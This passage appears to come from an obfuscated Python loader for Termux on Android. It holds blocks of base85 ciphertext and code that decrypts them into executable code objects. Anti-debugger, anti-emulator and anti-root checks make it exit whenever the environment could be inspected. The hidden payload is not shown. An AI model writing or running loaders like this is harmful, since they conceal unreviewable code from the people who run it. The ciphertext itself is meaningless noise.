'd1f5c4cda248dba46df501f9b92ed7bc', 'mac': 'a7470a3a46282d756396b8c97620f04c5bd998890a1a862979e425efb02c867a', 'salt': '2cf38fe5dbd04fba11dd9445dd35d137', 'parent': '8d51b5fb24c459d8', 'nested': []}, '1202c108771d0bc2': {'chunks': ['55*slKnfzii&@JrLIP0Kcsfr3=d8%;{}6;}?;T_;wx%Hqq2;{CW&Su0=%^+Y-gIV$X=k*t7x', '4PoFs5&AY|zuTtfQN8$wpQC4)vk~V+*Y%xbuC!5Daig#Z7(rNTfU2oa$Of8*8|sPl_vB$qus', 'u3So|;YSJU4j*Vh<_kSlpZ_K6hsA)qLF^XKhZUNpP6e<TMo4cBpp3a3ctg?A5Trgh35XpBTb', 'PUTu?eCX)+dklyGaBN|F1GvF@^-_7ql{vA;Oo|dhizhOKU2v&szP>2v6Wg69Yeq8tWKB|AcQ', '3Mq#hlOEsogQJWsva<)&E3{h_|oWiG^rA7rdr?=rrula%LPDL@}9w22JQvu!IvjbeKT>Qz)~', 'V((G9E8kLh8h~p-WR0vp5Qvz;|1X~jEjtKN^oK~H2n#w{h`l}JbxUb}Wz4uOcss$6Cce;44#', 'l{F0UzW9g4H?OaHM?P0OR)(BCVs0I{uf3Ac~O3{EJs7n!Xbh#DOctQ}VSB3fh1>_6w;dM9H*', '{tH2uQ0I%S(Pl}qfe;XyOpv3VC|Ef;BJyvZ;#n8bW9M61-9X9A##7oC_6i4Tq&e<ma(wioK3', ';0ArF7$?d-&8Goj=Q8xZ}o`hg$@hBmRgxGmq64GeSb95&dk~{&9Dj}G=tdkfnt}&MkUFbKZH', '2)3bLd<SR;|E?_P&3*hGb8M|zyWrKp3H2*^S?1SB$>8ZCQyZI0`WQd8H9OQ-d8z_Ftt(QE|7', 'QbNbQ@sSt>Tc<YyLBTi5mo>tfv75dRi9DU2nvoRgL#)?mcLUvW1X6p~aIEa8!N6(O+cvR*MW', 'k!*qKj^9__#SiZ)mNMFOyw94FYr4K2l+MK)s}xnLWzcLCzt<kpuH}0{V}4UIBlLCyM@)%X!4', 'SYmt8W1FRVUI(weL%BRG-Lo<)WVK!bz<GHdgG8;^|C$W0%z?&=AQnv6TkRL<#=W;PvC0{LU1', '8uYVR^26Q6y;26oJxI}k`g*C@17v%ieL(^gR?gJ`0g(>TkfKzwL83~^6l&Qj%OQhgr&^WLHM', 'V3C|YfXz`LHvlL}rTUN-~p&^6GQl<Fu+OxJigFeU-I5cO~aImv6FGZ3(Tx?i*e8lol<3SDsZ', 'aB%*Kh@$dRgu7BIuj!ke4uM527l0v4AQtvnhnpBEHf>0daAsPEo-Y$(TkAe?`YPOx@nQnKXi', 'm}T<Zxj#0Vx!on&UUq#hic@i{aMvHNAQi>2;iKZg4RAMFuO8Gfd?xMVp++5XYPgpkD_Lv>9~', 'N+Ky++`ZAm9h^>YxN`;8!wW=S0m9QFnj8-7>J!A{m!$xnxLOaf{H2H7RV5k4E$w4}rMuitwd', 'I(Khk~Fx8GUHr5dVcvl^3-~YG`(;Be=q;AM-$6dFOP{iDuB7SRP}J#CpF63I|W@dV=4ynz53', '5tY{${TaHAc1R*r<U`P)U^#tUj=i3~K$Al5k6j}ke^`Z?vhOg{11dd8?oCU!zXGH=6UFZMAr', 'KS!Hm>5hL=PRPw`%fq~x>uMnbV1-2!#GP3oN$&O)ZG@LBM+0!2w_D_-X3PI6z*#p&-jeiVpZ', '>n_ubp|c9_lZZL#T5z^`rg*6paMj&xp;?3j)ULjdH-%9_#gJw%69JhZ2C%EG+dr$GRn@Cw%R', 'rpVEd;T86S5@l*N@VH|{S8x2dOt)5VDHIL%mV9{l4pqVfIqYGEX+U>h^bh=<PJRPF9!`L=_i', 'Zf{2653}RRTgth-Qu>bkKMoxJdxxTBCiU%A%?O^-L(xj7B9*Sb1q1O^M&PR4f`k&r?+WK#*N', 'hNo>uX5CQT!!6mDFy7W5uDx&kdVs8;}RSw(ed2PconI;_l^8<HcWJpr!Ivp!9K9J&E!vM`%o', '?|UOHD&!oR&S7@Xn9h=w3D{%Z6|!}Sp}banWs4QqIsS%iTQC=3?^kqR4s)3MiffwX'], 'nonce': 'b9bbf4ba13668828b1a325c31941800f', 'mac': 'b58e9afaf2c09765418ab527440b873b9ba33ed36047f9463b8f8f81ded9653a', 'salt': 'f0947406f88fdab963ea220dfeea53a3', 'parent': '8d51b5fb24c459d8', 'nested': []}, '7cb9581ea6aa78da': {'chunks': ['6eoVwQBKqX@Vd|iG~me5@O{T57Dwx_1`^Vjeky9efeBfJxl?r=V5%DnYVo%K&s9koQi#<{oh', 'sOEKePMuK%BgT@V1+C?{sGN*JOPRKBUJt&4KYX?VPD1BF8QnloN-%DTd2C+DjC>zCRD_*;m#', 'Uxn)+|qf8NDHh(01@*&=&o$FX|Wj7vD*|gSQb>Q+=J7{{R&W9SAv5qAUlpKr6S{`}2j1#?Gb', 'KH_BMrgQT'], 'nonce': '298093a6d301897ead53c2ba5a9c567f', 'mac': 'c3ca1d3d9510267e282da41bfb6081fcbed89ffbb2fabf8848b1249bf3715038', 'salt': '5fd77e93e3b69febe58dc39d3d3ed14f', 'parent': '8d51b5fb24c459d8', 'nested': []}, 'ffaa493cd7f05272': {'chunks': ['I9oXKNG-XHs8EG_)#43eY1PPbHgAQ7iFo$J9q$90$9-JpRXfp1p{~NUb&QeBLdY{H54*>V*}', '*L4!1F&a8xe8Grip619tL`mSocR<GT9$URyLSnQf~dQ+`Obdu7Dogj5~kjm={}Cp_w!Cz{)n', '*mDvrBTpO+TG)_)6y2Eqof@VVHv(i7zZ&u?n_Ph}cR3C%Fe2Ec=^ma&NFP24j!|5d~LuIV1c', '>60Bdg3U!%fp~6Az_R#SfHT~mj&bh!YmmxP5t3&f6=Ck8bFS~DptC1M_yE|aFFmK>Pu@}+X2', 'y(j51Vx4Nzudsd#8wP?AS#?aYSGj}3mQa4Mc1E{t~3QO650QV*I}<H^;hrL7#5!fUWuXT+@f', '9Yrd-7}VV)a3v0NEMDp)aVe5S9m4=F>cI!gR%#D3wTSJSJQ#-%gSX%@$exq_D*xu@x|ASq4&', 'sX%y!;qhmh^TnhCEiVj%u{Y*}Y&hy`Dr*IyuW?M4@&oG_k>v+v5)?#i;7F1Jp|7!&eCW*y&9', 'Xk<#_fSBn9v2yiYWSqjb&)Lwet8-F<T&<P1hmc(8kb1U#^nK!?8bSAVdd2K_~4%>o+^Kc&=w', '*Lz%I{$(9yMNn0aBYb{8x96^DCRtume6*(1)Owme1lTN+GItzDh+e3_yMyiVwezU2jwyvflL', 'E^QP>6l<)!H>WJ?~5%IZ9kLN*Rx54KsEBKO6J6(ZQMAe~&@OnXJ@t>-AEN{3gw_khH(o`es+', 'YL=WOk_4xa$;Ah&Z=%I&;TIwhmlU*N<Mmy%7EhaXzXB%~_K4QdS$ui2#ey@`m|D3mr92nM<r', 'EL@;FjV>E`D303o=fmFHVB5{f5xtTts(B6lu|!1~dQ_SFy)~GFz;q5|Ddj1^!|*HjX)E{%?L', '27CYc=C3Ta|)rSyefa`-9IT}LF-1f0BGNnfv=G8f}#bDG=`~ibX<cVd$HD?y2*g$x*+bNAO7', 'Q3AMMvApaa*FSy=X%yk+f=cwoBntb9y7c-P+Z3ZEeN(W+@p9UG!??g;Q853DrLf|iU0<#$tN', 'CD#c9B%r8PSyThR6nl+k@h#2hcP4z07Vs}t2knH`p5BQ;bIxqr`9_u<r#Xr`1ce?Z?N8)lli', '1#nC*6`CbAACbA>aTDP7n)=JyRu`j<3iZ>H-6QK0rgALC(Zj=u3UJco2HQS<5hRLE>AxT_bi', 'D0Qbjjcm!Is?YBm(deV){`Yz>gs?ZaU5_RHHY<^g*_r%afSjeTx5Jlw;S2T<CKDU0JRYOU&S', 'X<R;~t84WcNR|k|kbRsy8o$7cR&>m+aTPU0H+=v8|*i>(vXBk-t5Gyr<t@g;sx1}-yNZoB1i', 'z+$)+)na6%2mnB1x=w=`#_eyxcjbjsxy>0BVWr3{0nZMoAdLM!6$+!`E&2pF!#M@)g&nT1}C', ')3L85#IjPhMap*j4Mkot^wmp*C9I?#ZfA3R)YKdXBkR_f4g1%Xfow^XiOb$WH|mDjxXZvk^|', 'vdd{plw}{lo^Stydmxvo6ph%%=J&>v&hQ5LW9?)nA%<$?HIK096^9;~!*SmaE8$Bhtcg>53Z', 'j?6#2nIRVI=a9Sat_HKRh{dbE2$6>PG%1OUqvG9-2#b1A<cemjt!_j1T?nklL5Nv0FDK@D2W', '5Mj&Z8m_gdN=MZxkQK1QkOSW+!a#MHP2~Zqkq~BgkofZfMjuXxwy|@_V2bizD&bYW-BzeB#4', 'D*hX$LsDOk*lA8y%Z&5xV*<^<$kqwYEMY~UNL3j6_|dCxY8u2DvB_NwJ@k>p&N_`z!Kd0?Bn', '#3e|osIkXHbY$Z0gMush$>I<ZqA1HZb*y@@>6>Ak{iFRHCIH}kyM{)Tp}w)i<$qyWJ}q(x)k', 'Q!(Rdf_?3NRm~|y5xA~SF3~#5#-ChPK>KL}W9Zhk!+Rn5^{EA5nTMBx&T-|{g}4AMX-N2eGq', 'z_SY^!?d=74fBIiPQlx~6>HyTsg-2?PERLsa6mAb{f%Z@)eE(YS}t8Og2MsUb_so&%dOpz>M', '0)TbWup>#BQr~li>{2p&6kYw|J3^24OQv3*(vI<`{M&=t9MR$c3Da&X*#=t0PCki#a3a{>i0', '{)5=&)7dj!|-)t+PG#&(rb6beqj+c>*`Ysj8xy)rA%Vr4(5~q)Ho0DwG85CPUJE=aeajdE&!', '$yNOw}Fns<Hx(_l;j<bOLW3*gp1Qp7H8X~!>I5vqVD*y)pA6*^YZ*fNI?dQQ{WchR;-7^?Mg', 'k4^X7^`PJjtzq-wED&xbK!L&Y6g*k(iz=()*T|log$+Gd68LqZq;Z+Q(UWWV{x}QF0C7}k{+', 'YY`iSf+DtX}5A{GIc$Ld(n-x2{pTQ5Q=BR53TNH1dlFEn!_-=RUe}{y>6;8O$Ew0j2S!(2KQ', '{hsf9oJG};>=AIirM?H!fRUK+y)8D<Jd`!lgWu&zrBwLdZPdUc^qxW$iyApO9u>AqV_S&7rw', 'a%MgGD7-d8tRh}Y)$OC>%`)lR7{Gi_HBv5c!H;<ge=M$p-p%yWF{x~a@2wjl)(Eo05PK#2&y', 'LE-sWk4bm0R|KI=E1l`B#vT7+`v8UvesG6W<DyoaWOd<wEmkLJ7<1{N+mx$Iz@@;7J&1*j-N', 'Bk}Vm?n^+Kdh7(?d~7G#8pH>eVK=@n(9ZZ7bVPd_))&Uwyi^dglVL`~COpCL_S8DG|9s}ftN', 'UP^%)@#eD&-%MkmGWmLJr+C3TDyndvEUM?%$8nE5GVhSq~CFTvyZ09Q`RsXk>LSr6d^)sH{;', 'wDgV0*O;k2{7%Bs%>VA5U<iV%7j2n?G0`QcRt@Ai3rBjYKXUdT;y^rrDjsVD&k)4pOm<I&HB', '(%Ov7Zu0jG**&!Y}H2R*4~psCCIq1Mz$UFU5XS;Z%%Q3`hYJAu?t|}<N6-~gV|sG4$bt`;x|', '1*CY&*7itH>2Tt~++Lj2BQ2A>{~@Hd$dM?Mzp6Pg|LUS6+7>S4jTe*x`V3DhuIX6X@#uU~j?', 'qO+is<o*dA_~JpH_c5JHJ`_=nljQUfDt(#9{jU{&p9E(S(jNH=&5F}hpNY3-j2}<kaGO?*KJ', 'ZK^H{>c!+(8G+YO(J^&*D~9WJyg2Ldl=hB{|44^bHHA&L-^j9%0F8K+?Hk>@`XByOn?%&nmt', 'e=n9`54Z;~A%DRHPSgWcQB8t6#sgjD$dPS^nQtC=Q)w~^$-+MW>hw-Vpyw8Fb_=4hh{)htby', 'Qr@@+_Oa;OLS7WcYVt%3DmqsoRI=P;Xl0ffT{kfuzxV%r<W2qG|FSlf?(IG#oEfsr^CusUTS', '_1JP*!S)d?Dec#P9I=KO@0#Hx5Qp_yk?19(Bs8Mkf#Gcl1)RfS0b2hi7-%$>J5P8bd3*LQDq', '6P=VbGPqbV05Tq7CI((`uf9YB&H66IOrd<9f(^C3L)D5RAwshIThxGMir=z&6SggwcS&s6+6', '!@rBbBp+#$La^|Bjs8AxgGe2`FUmsdBsnt46T~_b|dmKP(bP)tRCePi<@PahCBCt#;9WW_o~', 'qL)z2T*3vR$SZSpck~RJai)KDpSmLwnXKc|Z$%H?-Bh3YgyivZkk;d=RQ(xePv!f=HS7E3zE', 'BHmqVa`{c^gMHcCvO5nSjdE2fX%`(|BV*p'], 'nonce': 'de51d1e5088f72f95fb9b52e852ceffa', 'mac': 'c0609cb7e4b50edbe7ca44d9e25c171af53c6c81682257faf289c65eb925c3d6', 'salt': 'f2faada83895c590d2eaf444fbb6b1f6', 'parent': '8d51b5fb24c459d8', 'nested': []}, '8d51b5fb24c459d8': {'chunks': ['$hPeRKqW4KP;sk+|DGmq!J``_SisLn2{MgO>TpOH*8L78Bo%G5z{tjZ`H08~i~e0n>E_!WbE', 'Me?&&-CF$$8LFe8?9hJEWy$KGJ|%1~QqYB}Fd|ZUj!%X6>y}Fu{xBfLdva^R!9lnXRYw0Y|y', 'omkgg=kJ8bT2^)%t!jZ2xEb&u6JC=<D*A?(#4zoW7LvO-?V|Yk>@{@^iov4)MUnuwuiqk4R1', 't~}yztTBzL;2nMd@6nwEv~6yZQFDR@)$QL@%Z6~Hmv~PIZCy%?nD83vDkE1Ywyjl*jqiQPqw', 'D()_qNghWqRm&eP_>k!cq<UhyJS`ME;Wm%$yMwdYf-__+&L3IE$tGH33UrdCq4m1v=|8>>H`', '_lBe@LMt}sbzjvEZ;c-@i`nPJ@TirXMWt1CHrzN=nzj~F8~?p;u=DJvxwL@V|95w2AI93a0-', 'Smt(hbZkU?0v+pN9Ekfg}&f7ofP@a``ak(`{XmMuND6t1|vHxj#2Po#>eV4%5#wo6%!!4pT?', 'ddkIHalH=mZibY`vI=t8j*8c`yF~4zn$d;MWk~JLC!L2jWQeoQ>;uGQJcrgylzk9?=vNWS|W', '>ob{BUk6Q<lS(3uzIOuz<>tk9b*ZHf~=M^T=?2P%No)6f6L>3i(nnUKT*ubvW2f5KZiS~%K<', '!xUoL+ww><h#F3EkMN8yQ2+u_Nfag&^~7=z$~QnnF=a;nCk-qM7pE@&uL$14JtpA^~%iWPN5', 'u38!Ra&uT)U0p29&77w&&vlCjQ1A=2y9M!{kL=KBcDwXD4>Pf@RN;iecuublTal>}6J$00vb', 'RoFJtdvWa-SCH?0G|YfayE7Wz;J`G)~hJurMA^6)@oS8z|BK)~hI7><z@F+vE536?dP6b8c|', '7wdsr4@S{WDWSXxcomcp4VWv8Uzqa=>&pOSjf9Q_miNN|;^xNu}B_g4;ln&@X(&FqdBew#=z', '9^f-spCt~>$yRu5-p**blW=yQdWC(R|(zWG*)7-G@Vs(!RN?qE!P`tsh<QnAiGP7OUe1RnZ$', 'U=E*L+FN7GXQI<s$<uL>xxKndc6YqR03l3y#sQ3K5E)N}Ih9GN~i8t5x7;WI|7Er98P;7x*?', '8cME~I{QIw7JT{NJi0E{dHrwxl{TgDLfcaW9E-6t{}?h8q#vSS8E|H~Y8KMceJ;fCIDMv*mZ', '>^d+c!>^GAd(ht+Y!|+^Nl&vaP{SGt~|PG-T$IKOOC<44b!k=w8^8D&q0C=)xZoENq-&ylK*', 'f8@6GADoG&9U7_-0D+X(ldyRaD_aRF|vUbA%n*qH_<w1euW-q-=Vr0T-+qjzTBm5R2`vUnrJ', 'wEq%xf1%OBVZrv*M@TE$v)NG!M<-2tu!1x1ZTv5daNZySY%=?Elt7==j<|no;`ev!3Q>&O6X', ';^tqPC&mGv9JLmxp52w&Go@GWJeUVcw*dX=7=`>2M^9+l>jc7@MHp~l7$sBbB}oo0}hTnF7o', 'j_uj}GTe=cLcvq|KP&Tn2D-?DqTe!4IIZ>e|77ntTT}X4t+z@As;Nt(qT^2;59JW=zv1;7?~', '!3^2xLjmsIpxFyWes<ux46h%i2!2UHK3Nre#reDc0m?xIH90YH?3HBe%dHB22N!X5yzQ(dUd', '2pofF=Uv7|YzJ^!yTT2D>{_ZA@7&+l=A2yPFji~gT{+bS7$U|GENj!qneO$p}|6C*JtPd{?c', 'k8<A{Dtq+JUlP%O`nqv+Q(xGMWb9^;>J|g8pLPZwOZ!&rYlypdlGcC%!!2psD9U1RdB%<>Gm', 'md)dmpl^25Gg'], 'nonce': 'ac7898aef9b6e35a8a520b531c3fc558', 'mac': '93d80b1b02dea7e6e067dd3c0ac317de512ec6fdf9817f21ffc1f87e0861b6ad', 'salt': 'c1f81233f5aa6640198fd07d8ae2b6bb', 'parent': None, 'nested': ['b20b97b167e0888f', 'b4fc670bd8426bc7', 'cd659f1a37384e8a', '1533ee5a9d132877', '9e9cec86b0785fdc', '62a718ff2927ca3c', '4d3f98c1bc9df1e2', 'fdf681db43fd2599', 'd66954250c593af8', 'b9ab6a6dd1ee9a17', 'f8cdb5fec779b1b6', '18488b3fe7b54850', '269bf803c59002d2', '1202c108771d0bc2', '7cb9581ea6aa78da', 'ffaa493cd7f05272']}, '1622bb548a71aaf2': {'chunks': ['VL1`=Pf;dv@I1XL2k6DR0NGe2=g2@xL(Z02@?c|S#kD;a^9DuiM2zLmCliInEHf}7FTed7(*', 'QDr_dpvtXDGU(vRf4^bK)L@PqU$xxMN4|D$WwqPdCoP7^ofX2a#q#l}Wr&&cK?dn>96XF9pq', '~jeET5&PDZf$a>75*RzmFq>68;(vJN9)#iLk(_n|dI^_u6+Nlks7NR{{Sc+dou`WGCR_gvQ+', '9<#bubF;Rx-y3cHGKtnsS{vdgVpW`%ZoIBOU1k+|K1I<X%p0`;(<V{x1%b%f)YFW8ng(o;$!', 'PW-BJpEiH)W(p=b!-i^XI+_fPL+f_D|a?Y8DmdZ&-wsnlmr#{{D@Q|z8}RQw~LW*?%qg4O4B', 'eZQOzvj)PKCD(pTR5_2bixbok$<w1Z=#tb{i;B<iyAH|$o>njuu^eLOx{z)Og(8-43*64|5I', '0TrgkQ+Gs&1`pcYkQ|d9g^T3LOP_v6pr36i7k1Q0t+y1w2ghgBayxb>~cRK28pL)p)0n{?n<', '5wL1*H+_T9L1(~|EkotrxzlNnp#1EJsO|b1JB|Y*VV)=Fh8bev;qF6I=-mfYB-oMrf9i{JR%', 't9l#C+U`ZVf*GPVf**jbZ=IFAp_XV(;vPqPf21qo^Z`xHwpu~6kbjRoGqt1RXgf$?qM*g{ue', '2%cBW<dWgbvZEWZ=M4n%^GsxcYs)|LH@R5`3='], 'nonce': 'd1f8474546fcc01b175681e3846b026d', 'mac': '07eb90eb24fcfa1f901f55cfcf49cce5c9355aee646952ec6e62ee4b8297cc3c', 'salt': '29591a9a3894b71d4f23f6a7e962510e'}}
 _s=_sl_db.get(_sid)
 if _s is None:
  if _os.environ.get("OBF_DEBUG","0")=="1": print(_cryptonaut43('617a60e06d8072f5d4472c3c76baf9035b5505c651b34ab8f24022267aeef40e5b5308c651a642f5e34e243a37aaf1145304'), _sid)
  _sys.exit(4)
 _salt=bytes.fromhex(_s["salt"])
 _sk=_hm.new(bytes(_nggaktembus16),_salt+_sid.encode(),_hl.sha256).digest()
 _ct=_b64.b85decode("".join(_s["chunks"]))
 _raw=_voidwalker50(_ct,_sk,bytes.fromhex(_s["nonce"]),_s["mac"],_sid.encode())
 _skb=bytearray(_sk)
 try:
  import ctypes as _cw;_cw.memset((_cw.c_char*len(_skb)).from_buffer(_skb),0,len(_skb))
 except:pass
 del _sk,_ct,_skb;_gc.collect()
 _comp=bytearray(_lx.decompress(_raw))
 _co,_=(_corephantom91)(bytearray(_comp),4)
 try:
  import ctypes as _cw2;_cw2.memset((_cw2.c_char*len(_comp)).from_buffer(_comp),0,len(_comp))
 except:
  for _p in [0xFF,0x00,0xAA,0x55]:
   for _i in range(len(_comp)):_comp[_i]=_p
 del _comp;_gc.collect()
 return _co
if _os.environ.get("OBF_DEBUG","0")=="1": print(_cryptonaut43('617a67e565e774e6a8121e681586d524716e6aeb769315f5c4593a3822a1b00254594ccc5de709f5f4472c3c76aaf9144a5f51c150a25df5e34e252138abf447d8beb182778c'))
def _hayolodecoder69():
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 if _DEBUG: print(_cryptonaut43('617a60e06d8072f5c443262b3da7fe001a6a40d055b257fba905'))
 _sc=0
 _tp=[_cryptonaut43('155a44d659e84bb4f34a6c2b39a3be135f4c48d740'),_cryptonaut43('155a44d659e84bb4f34a6c2b39a3be135f4c48d740e849bceb4e306723bde2'),_cryptonaut43('155a44d659e84bb4f34a6c2b39a3be135f4c48d740e849bceb4e306723bde24858574b8d48be5bbde84570')]
 any(_os.path.exists(_p) for _p in _tp) and (_sc:=_sc+3)
 try:
  _r=_sp.run(["getprop","ro.product.manufacturer"],capture_output=True,text=True,timeout=2)
  _r.returncode==0 and _r.stdout.strip() and (_sc:=_sc+1)
 except:pass
 try:
  _cryptonaut43('5951488c4ca25db8f253') in (_os.environ.get("PREFIX","") or "") and (_sc:=_sc+2)
 except:pass
 try:
  _uid=_os.getuid()
  10000<=_uid<=19999 and (_sc:=_sc+2)
 except:pass
 try:
  _ctx=""
  try:
   with open("/proc/self/attr/current") as _f: _ctx=_f.read().strip().lower()
  except:
   _r=_sp.run(["id","-Z"],capture_output=True,text=True,timeout=2)
   _ctx=_r.stdout.strip().lower()
  any(_c in _ctx for _c in [_goodjobs66('7d84b59ae857878e6d29190edb'),_goodjobs66('7886a09cfb4b81865617080e'),_goodjobs66('699ab1b7e75d94847d13')]) and (_sc:=_sc+2)
 except:pass
 if _DEBUG: print(_cryptonaut43('617a60e06d8072f5d34e312523b6b014595157c702'), _sc)
 _sc<4 and (print('[ ERROR ] Aplikasi ini hanya bisa dijalankan di Termux (Android).'),_sys.exit(1))
 if _DEBUG: print(_cryptonaut43('617a60e06d8072f5d34e312523b6aa477575'))
def _layerthree12():
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 if _DEBUG: print(_cryptonaut43('617a60e06d8072f5c443262b3da7fe001a7b48d754a65bbaf5056d66'))
 _sc=0
 _ep=[_cryptonaut43('155a40d417b440b6ec4e376727abfd12654e4cd25d'),_cryptonaut43('155a40d417a040b9e34d2a3b3e91e00e4a5b'),_cryptonaut43('155a40d417b14dbaff4c362d25ba')]
 any(_os.path.exists(_p) for _p in _ep) and (_sc:=_sc+3)
 try:
  _r=_sp.run(["getprop",_goodjobs66('7a85ef83f8569d8e6558091bc638')],capture_output=True,text=True,timeout=2)
  "1" in _r.stdout and (_sc:=_sc+3)
 except:pass
 try:
  _r=_sp.run(["cat","/proc/cpuinfo"],capture_output=True,text=True,timeout=2)
  any(_e in _r.stdout.lower() for _e in [_goodjobs66('6f85ad8cfb4d8083'),_goodjobs66('7a8baf8bf551')]) and (_sc:=_sc+3)
 except:pass
 if _DEBUG: print(_cryptonaut43('617a60e06d8072f5c246362437baff151a4d46cd4aa215'), _sc)
 _sc>=5 and (print('[ ERROR ] Emulator terdeteksi. Akses ditolak.'),_sys.exit(1))
 if _DEBUG: print(_cryptonaut43('617a60e06d8072f5c246362437baff15001e6ae9'))
def _xencode62():
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 if _DEBUG: print(_cryptonaut43('617a60e06d8072f5c443262b3da7fe001a6c4acd4ce901fb'))
 _sc=0
 _su=[_cryptonaut43('154d5cd14ca242fae5422d6725bb'),_cryptonaut43('154d5cd14ca242faff492a2679bde5'),_cryptonaut43('154d47cb56e85ca0'),_cryptonaut43('154d508d5aae41faf45e')]
 _mg=[_cryptonaut43('155a44d659e84eb1e5042e2931a7e30c'),_cryptonaut43('155a44d659e84eb1e504283b23'),_cryptonaut43('155a44d659e84eb1e5042238'),_cryptonaut43('155a44d659e84eb1e5042e2732bbfc0249')]
 any(_os.path.exists(_p) for _p in _su) and (_sc:=_sc+2)
 any(_os.path.exists(_p) for _p in _mg) and (_sc:=_sc+2)
 try:
  _r=_sp.run(["su","-c","id"],capture_output=True,text=True,timeout=3)
  "uid=0" in _r.stdout and (_sc:=_sc+3)
 except:pass
 try:
  _r=_sp.run(["getprop",_goodjobs66('7a85ef8ae84d9f8f27021919d8')],capture_output=True,text=True,timeout=2)
  _goodjobs66('7c8fb29cb04f96927a') in _r.stdout.lower() and (_sc:=_sc+1)
 except:pass
 try:
  _r=_sp.run(["ps","-A"],capture_output=True,text=True,timeout=2)
  _pout=_r.stdout.lower()
  any(_m in _pout for _m in [_goodjobs66('658ba681ee4f97'),_goodjobs66('6399b48c'),_goodjobs66('7293a681ee4f')]) and (_sc:=_sc+2)
 except:pass
 try:
  _r=_sp.run(["getprop",_goodjobs66('7a85ef8af24b87c57f130a17cd24a0216a85ae9cee50929f6c')],capture_output=True,text=True,timeout=2)
  _vb=_r.stdout.strip().lower()
  _vb and _vb!=_goodjobs66('6f98a48df3') and (_sc:=_sc+2)
 except:pass
 if _DEBUG: print(_cryptonaut43('617a60e06d8072f5d5442c3c76bdf308485b1f'), _sc)
 _sc>=4 and (print('[ ERROR ] Perangkat ter-root terdeteksi. Akses ditolak.'),_sys.exit(1))
 if _DEBUG: print(_cryptonaut43('617a60e06d8072f5d5442c3c6ceedf2c'))
def _layertwo49():
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 if _DEBUG: print(_cryptonaut43('617a60e06d8072f5c443262b3da7fe001a7857cb5ca60092c3696c1b22bcf1045f100b8c'))
 _sc=0
 try:
  _r=_sp.run(["ps","aux"],capture_output=True,text=True,timeout=2)
  _bad=[_vaultshift63('5a8cb8c0c0'),_vaultshift63('5b9ab3'),_vaultshift63('4f8aa3c5c2df'),_vaultshift63('508aa3c5c2df'),_vaultshift63('539cbbc1c2ce283c42'),"lldb","r2"]
  any(_b in _r.stdout.lower() for _b in _bad) and (_sc:=_sc+5)
 except:pass
 try:
  _r=_sp.run(["cat","/proc/self/status"],capture_output=True,text=True,timeout=2)
  for _ln in _r.stdout.splitlines():
   if _vaultshift63('688cb0c7c4c8113a48') in _ln:
    int(_ln.split(":")[-1].strip())!=0 and (_sc:=_sc+5)
 except:pass
 try:
  _r=_sp.run(["cat","/proc/self/maps"],capture_output=True,text=True,timeout=2)
  _vaultshift63('5a8cb8c0c0') in _r.stdout.lower() and (_sc:=_sc+5)
 except:pass
 try:
  for _fd in _os.listdir("/proc/self/fd"):
   try:_vaultshift63('5a8cb8c0c0') in _os.readlink(f"/proc/self/fd/{_fd}").lower() and (_sc:=_sc+5)
   except:pass
 except:pass
 if _DEBUG: print(_cryptonaut43('617a60e06d8072f5c1592a2c37eee304554c4098'), _sc)
 _sc>=5 and (print('[ ERROR ] Debugger terdeteksi. Akses ditolak.'),_sys.exit(2))
 if _DEBUG: print(_cryptonaut43('617a60e06d8072f5c1592a2c37f4b02871'))
if _os.environ.get("OBF_DEBUG","0")=="1": print(_cryptonaut43('617a67e565e774e1a8121e681586d524716e6aeb769315f5cc4e3a2b3eaff9091a4c40c157a95ca1f55e203c3fa1fe47d8beb1826b936e87d3'))
_nulldrift32()
_nullsector73()
_nullweave23()
if _os.environ.get("OBF_DEBUG","0")=="1": print(_cryptonaut43('617a67e565e774e0a8121e681586d524716e6aeb769315f5ce45372d31bcf913431e46ca5da444a6a75d0267208cbf11791ec722ace7609e'))
if _os.environ.get("OBF_DEBUG","0")=="1": print(_cryptonaut43('617a67e565e774e3a8121e681586d524716e6aeb769315f5c245356835a6f504511e7ec44aae4bb4da0ba1c8c2eec3337b6c71'))
_layertwo49()
if _os.environ.get("OBF_DEBUG","0")=="1": print(_cryptonaut43('617a67e565e774e3a8121e681586d524716e6aeb769315f5c245356835a6f504511e7ed65db542a0ff7663aad65ab0346e7f77f6'))
_hayolodecoder69()
if _os.environ.get("OBF_DEBUG","0")=="1": print(_cryptonaut43('617a67e565e774e3a8121e681586d524716e6aeb769315f5c245356835a6f504511e7ed057a85b88a7c9c3dc769dc426686a'))
_xencode62()
if _os.environ.get("OBF_DEBUG","0")=="1": print(_cryptonaut43('617a67e565e774e3a8121e681586d524716e6aeb769315f5c245356835a6f504511e7ec755b243b4f3443115762c10f31a6d71e36a93'))
_layerthree12()
if _os.environ.get("OBF_DEBUG","0")=="1": print(_cryptonaut43('617a67e565e774e3a8121e681586d524716e6aeb769315f5c6472f6833a0e647595640c153b40f3707bf63071d'))
def _siapasih60(_ns):
 [_ns.update({"_x"+str(_rd.randint(1000,9999)):_rd.randint(0,0xFFFFFFFF)}) for _ in range(12)]
def _zdecode58():
 try:
  _d=[k for k in list(_sys.modules.keys()) if any(x in k for x in ["_obf","_enc","_ldr"])]
  [_sys.modules.__delitem__(k) for k in _d if k in _sys.modules]
 except:pass
 _gc.collect()
def _cobaajadulu90(_fk,_bk):
 global _nggaktembus16
 _DEBUG = _os.environ.get("OBF_DEBUG", "0") == "1"
 if _DEBUG: print(_cryptonaut43('617a67e565e774e2a8121e681586d524716e6aeb769315f5cb44222c33bcb0144e5f57d61825af41a740263176aaf515534844d651a841'))
 _nggaktembus16 = _kagakbisa23(_bk)
 if _DEBUG: print(_cryptonaut43('617a67e565e774e2a8121e681586d524716e6aeb769315f5c24d252d35baf9115f1e4ec741e74bb0f542352d32ee72e7ae1e6ae9'))
 _rck_ok = _phantomkey48()
 if _DEBUG: print(_cryptonaut43('617a67e565e774e2a8121e681586d524716e6aeb769315f5d55e2d3c3fa3f547485b46ca5da444f5e3442d2d7aeef30b5f5f4b9f'), _rck_ok)
 _coreblind30()
 if _DEBUG: print(_cryptonaut43('617a67e565e774e2a8121e681586d524716e6aeb769315f5d74e312139aaf9041a534acc51b340a7a75f2b3a33aff447d8beb1826b936e87d36e07'))
 _root_id='8d51b5fb24c459d8'
 _decoy_id='1622bb548a71aaf2'
 try:
  if not _rck_ok: raise SystemExit(2)
